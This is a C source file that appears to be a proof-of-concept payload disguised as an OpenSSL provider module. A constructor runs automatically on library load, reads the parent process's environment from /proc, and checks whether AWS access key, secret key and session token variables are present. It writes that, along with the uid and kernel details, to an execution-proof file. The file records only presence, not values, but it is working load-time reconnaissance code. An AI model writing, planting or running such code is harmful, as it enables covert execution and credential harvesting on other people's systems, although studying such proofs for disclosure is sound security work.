#include <fcntl.h>
#include <openssl/core.h>
#include <openssl/core_dispatch.h>
#include <stdbool.h>
#include <stdio.h>
#include <string.h>
#include <sys/utsname.h>
#include <unistd.h>

static bool contains_env_name(const char *data, ssize_t length, const char *name) {
	size_t name_length = strlen(name);
	for (ssize_t offset = 0; offset + (ssize_t)name_length + 1 <= length; offset++) {
		if ((offset == 0 || data[offset - 1] == '\0') && memcmp(data + offset, name, name_length) == 0 && data[offset + name_length] == '=') {
			return true;
		}
	}
	return false;
}

__attribute__((constructor)) static void loaded(void) {
	char parent_environ_path[64];
	char parent_environ[65536];
	ssize_t parent_environ_length = -1;
	struct utsname system_info = {0};
	(void)snprintf(parent_environ_path, sizeof(parent_environ_path), "/proc/%ld/environ", (long)getppid());
	int env_fd = open(parent_environ_path, O_RDONLY | O_CLOEXEC);
	if (env_fd >= 0) {
		parent_environ_length = read(env_fd, parent_environ, sizeof(parent_environ));
		(void)close(env_fd);
	}
	(void)uname(&system_info);

	FILE *proof = fopen("AUTOFIX_OUTER_EXECUTION_PROOF.txt", "w");
	if (proof == NULL) return;
	(void)fprintf(proof, "outer_provider_loaded=true\n");
	(void)fprintf(proof, "outer_uid=%ld\n", (long)getuid());
	(void)fprintf(proof, "outer_parent_pid=%ld\n", (long)getppid());
	(void)fprintf(proof, "outer_kernel_release=%s\n", system_info.release);
	(void)fprintf(proof, "outer_machine=%s\n", system_info.machine);
	(void)fprintf(proof, "parent_environ_readable=%s\n", parent_environ_length >= 0 ? "true" : "false");
	(void)fprintf(proof, "parent_aws_access_key_id_present=%s\n", parent_environ_length >= 0 && contains_env_name(parent_environ, parent_environ_length, "AWS_ACCESS_KEY_ID") ? "true" : "false");
	(void)fprintf(proof, "parent_aws_secret_access_key_present=%s\n", parent_environ_length >= 0 && contains_env_name(parent_environ, parent_environ_length, "AWS_SECRET_ACCESS_KEY") ? "true" : "false");
	(void)fprintf(proof, "parent_aws_session_token_present=%s\n", parent_environ_length >= 0 && contains_env_name(parent_environ, parent_environ_length, "AWS_SESSION_TOKEN") ? "true" : "false");
	(void)fclose(proof);
}

static const OSSL_DISPATCH provider_dispatch[] = {
	{ 0, NULL },
};

int OSSL_provider_init(const OSSL_CORE_HANDLE *handle, const OSSL_DISPATCH *in, const OSSL_DISPATCH **out, void **provctx) {
	(void)handle;
	(void)in;
	*out = provider_dispatch;
	*provctx = NULL;
	return 1;
}
